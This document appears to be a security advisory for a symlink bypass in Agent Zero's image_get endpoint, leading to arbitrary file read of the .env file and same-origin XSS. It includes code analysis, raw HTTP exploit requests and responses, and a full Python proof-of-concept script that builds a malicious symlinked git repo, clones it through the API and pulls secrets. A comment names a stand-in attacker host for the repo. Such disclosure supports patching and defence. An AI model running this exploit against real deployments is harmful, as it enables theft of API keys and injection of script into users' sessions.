# Agent Zero image_get symlink bypass (CVE-2026-47118 / CVE-2026-47119 fix bypass): arbitrary file read + same-origin XSS

## Vulnerability Introduction

Agent Zero's `/api/image_get` only checks the extension of the requested path against an image allowlist and requires the resolved path to stay inside the Agent Zero base directory; `resolve()` follows symlinks. In the default no-login deployment, an attacker can clone their own git repository via `POST /api/projects` (`action=clone`), and symlinks in the repository land under `usr/projects/<name>/`. Using this:
- `leak.png -> ../../.env`: requesting `image_get?path=/a0/usr/projects/imagepoc/leak.png` returns `usr/.env`;
- `x.jpg -> payload.html`: requesting `image_get?path=/a0/usr/projects/imagepoc/x.jpg` is served as HTML with no CSP, executing script in Agent Zero's origin.

This is a bypass of the CVE-2026-47118 / CVE-2026-47119 fix (which only blocks symlinks escaping the base directory).

**CWE:** CWE-59, CWE-200, CWE-79 · **CVSS 3.1:** 8.2 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N`, default no-login deployment) · **Affected version:** agent0ai/agent-zero @ a6e41ca5330a (main, 2026-11-20) · **Repository:** https://github.com/agent0ai/agent-zero

**Preconditions:** default deployment with no `AUTH_LOGIN` configured; the attacker can reach the Web UI port (default `5000`); the target can reach the attacker's git repository; Linux/Docker target (git creates symlinks by default); the XSS variant requires a browser that has visited the WebUI (so the `csrf_token_<runtime_id>` cookie exists).

## vulnerability analysis

**1. Extension check uses the raw path; `resolve()` follows symlinks:** `api/image_get.py:43-50` takes the request suffix with `os.path.splitext(path)`; `api/image_get.py:95-114` first calls `candidate.resolve(strict=False)` (following symlinks), then only checks `resolved.relative_to(base_dir)` — a link target inside the base directory passes.

![api/image_get.py 35-50 — file_ext is taken from the raw path](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-get-ext.png)

![api/image_get.py 95-114 — resolve(strict=False) follows symlinks, then only relative_to(base_dir)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-image-get-resolve.png)

```python
file_ext = os.path.splitext(path)[1].lower()
if file_ext in IMAGE_EXTENSIONS:
    local_path = _resolve_allowed_image_path(path)
...
resolved = candidate.resolve(strict=False)   # follows symlinks
resolved.relative_to(base_dir)               # only checks inside base dir
```

**2. Response body and Content-Type follow the resolved target:** `send_file(local_path)` serves the resolved file: `usr/.env` returns its content, `payload.html` is returned as `text/html`. `_set_image_headers()` only adds CSP for raw `.svg/.svgz` suffixes, so a `.jpg` request resolving to `.html` has no CSP.

**3. Symlink drop point:** `api/projects.py:66-97` `clone_project()` uses the request's `project.git_url` directly; `helpers/projects.py:121-136` `clone_git_project()` runs `git.clone_repo(git_url, abs_path)`, cloning the repository to `usr/projects/<name>`, where symlinks from the repository are materialized as-is.

![api/projects.py 66-97 — clone_project reads git_url](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-clone-api.png)

![helpers/projects.py 121-136 — git.clone_repo(git_url, abs_path) under usr/projects/<name>](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-clone-helper.png)

**4. Auth / CSRF:** with no login configured, `requires_auth` passes directly (`helpers/api.py:175-183`), and `/api/csrf_token` returns a token + session unauthenticated. In the XSS case, the WebUI sets the `csrf_token_<runtime_id>` cookie (`webui/js/api.js:222`), and `csrf_protect` accepts the cookie fallback (`helpers/api.py:197`), so a browser navigating directly to the `image_get` URL passes the CSRF check.

**Fix bypass:** CVE-2026-47118 / CVE-2026-47119 only block symlinks escaping the base directory; symlinks pointing to sensitive files / HTML inside the base directory remain unprotected.

## Vulnerability reproduction

### data packet (attacker Git repository with symlinks)

```text
repo:
  payload.html                (same-origin HTML/JS)
  leak.png   -> ../../.env    (symlink)
  x.jpg      -> payload.html  (symlink)

$ git add . && git commit -m "poc"
$ git ls-files -s
120000 ... 0   leak.png
100644 ... 0   payload.html
120000 ... 0   x.jpg
```

Local note: Windows defaults to `core.symlinks=false`; `git config --global core.symlinks true` is needed to match the Linux/Docker default (git materializes real symlinks).

### data packet (POST /api/projects action=clone)

```http
POST /api/projects HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>; csrf_token_<runtime_id>=<csrf-token>
X-CSRF-Token: <csrf-token>
Content-Type: application/json

{"action":"clone","project":{"name":"imagepoc","title":"imagepoc","description":"","instructions":"","color":"#3b82f6","git_url":"file:///C:/Users/sb/AppData/Local/Temp/cve_art/imagepoc_repo","git_token":"","file_structure":{"enabled":false,"max_depth":0,"max_files":0,"max_folders":0,"max_lines":0,"gitignore":""}}}
```

Response HTTP 200: `{"ok": true, "data": {"name": "imagepoc", ..., "git_status": {"is_git_repo": true, ...}}}`

On target disk after clone:
```
usr/projects/imagepoc/leak.png  -> symlink -> ../../.env
usr/projects/imagepoc/x.jpg     -> symlink -> payload.html
usr/projects/imagepoc/payload.html
```

![POST /api/projects action=clone data packet](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-p0-clone.png)

### data packet (GET /api/image_get?path=/a0/usr/projects/imagepoc/leak.png)

```http
GET /api/image_get?path=/a0/usr/projects/imagepoc/leak.png HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>; csrf_token_<runtime_id>=<csrf-token>
X-CSRF-Token: <csrf-token>
```

Response HTTP 200:

```text
Content-Type: application/octet-stream
Content-Disposition: inline; filename=.env
X-Content-Type-Options: nosniff
X-File-Type: image

A0_PERSISTENT_RUNTIME_ID=220b5fb5d8e522a7692ab50fd6ef1f8b

DEFAULT_USER_UTC_OFFSET_MINUTES=480
API_KEY_OTHER=sk-****
AZ_POC_SECRET=HELLO_FROM_DOTENV_20261219

DEFAULT_USER_TIMEZONE=Asia/Shanghai
```

![image_get leak.png data packet — returns usr/.env contents](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-p1-leak.png)

### data packet (GET /api/image_get?path=/a0/usr/projects/imagepoc/x.jpg)

```http
GET /api/image_get?path=/a0/usr/projects/imagepoc/x.jpg HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>; csrf_token_<runtime_id>=<csrf-token>
X-CSRF-Token: <csrf-token>
```

Response HTTP 200:

```text
Content-Type: text/html; charset=utf-8
Content-Disposition: inline; filename=payload.html
X-Content-Type-Options: nosniff
X-File-Type: image
(no Content-Security-Policy -- CSP is only added for .svg/.svgz request paths)

<!doctype html>
<html><body>
<h1 id="xss">XSS_PENDING</h1>
<pre id="info"></pre>
<script>
document.title = 'XSS_OK';
...
</script>
</body></html>
```

![image_get x.jpg data packet — served as text/html with no CSP](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-p2-xss.png)

![browser navigating to the x.jpg image_get URL — same-origin script executed](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-xss-exec.png)

### Result

1) `leak.png` reads `usr/.env` (`API_KEY_OTHER` masked as `sk-****`):

```text
A0_PERSISTENT_RUNTIME_ID=220b5fb5d8e522a7692ab50fd6ef1f8b

DEFAULT_USER_UTC_OFFSET_MINUTES=480
API_KEY_OTHER=sk-****
AZ_POC_SECRET=HELLO_FROM_DOTENV_20261219

DEFAULT_USER_TIMEZONE=Asia/Shanghai
```

2) `x.jpg` same-origin XSS: after opening `http://127.0.0.1:5000/api/image_get?path=/a0/usr/projects/imagepoc/x.jpg`, `document.title = XSS_OK`, the page shows `XSS_OK - same-origin script executed (cloned project)`, and `origin = http://127.0.0.1:5000`.

### PoC script

```python
import os, subprocess, pathlib, requests

BASE = "http://127.0.0.1:5000"

# ---------- attacker: malicious git repo with symlinks ----------
repo = pathlib.Path("imagepoc_repo")
repo.mkdir(exist_ok=True)
(repo / "payload.html").write_text(
    "<!doctype html><h1 id='xss'>XSS_OK</h1>"
    "<script>document.title='XSS_OK';"
    "document.getElementById('xss').textContent='XSS_OK same-origin';</script>"
)
for link, target in (("leak.png", "../../.env"), ("x.jpg", "payload.html")):
    if os.path.lexists(repo / link):
        os.remove(repo / link)
    os.symlink(target, repo / link)
subprocess.run(["git", "-C", str(repo), "init", "-q"])
subprocess.run(["git", "-C", str(repo), "add", "."])
subprocess.run(["git", "-C", str(repo), "commit", "-qm", "poc"])
# [attacker] push to a target-reachable repo, e.g. https://attacker.example/imagepoc.git
repourl = "file://" + repo.resolve().as_posix()   # local demo; use the attacker repo URL in a real attack

# ---------- exploit ----------
s = requests.Session()
s.headers.update({"Origin": BASE, "Referer": BASE + "/"})
tok = s.get(BASE + "/api/csrf_token").json()["token"]

r = s.post(BASE + "/api/projects",
           headers={"X-CSRF-Token": tok, "Content-Type": "application/json"},
           json={"action": "clone", "project": {
               "name": "imagepoc", "title": "imagepoc", "description": "", "instructions": "",
               "color": "#3b82f6", "git_url": repourl, "git_token": "",
               "file_structure": {"enabled": False, "max_depth": 0, "max_files": 0,
                                  "max_folders": 0, "max_lines": 0, "gitignore": ""}}})
print("clone:", r.status_code, r.json().get("ok"))
name = r.json()["data"]["name"]

# 1) arbitrary file read: symlink leak.png -> ../../.env
r = s.get(BASE + "/api/image_get", params={"path": f"/a0/usr/projects/{name}/leak.png"},
          headers={"X-CSRF-Token": tok})
print("leak:", r.status_code, r.headers.get("Content-Type"))
print(r.text)

# 2) same-origin XSS: symlink x.jpg -> payload.html served as text/html, no CSP
r = s.get(BASE + "/api/image_get", params={"path": f"/a0/usr/projects/{name}/x.jpg"},
          headers={"X-CSRF-Token": tok})
print("xss:", r.status_code, r.headers.get("Content-Type"), "CSP:", r.headers.get("Content-Security-Policy"))
# open BASE + f"/api/image_get?path=/a0/usr/projects/{name}/x.jpg" in a browser that has visited the WebUI (csrf cookie set)
```
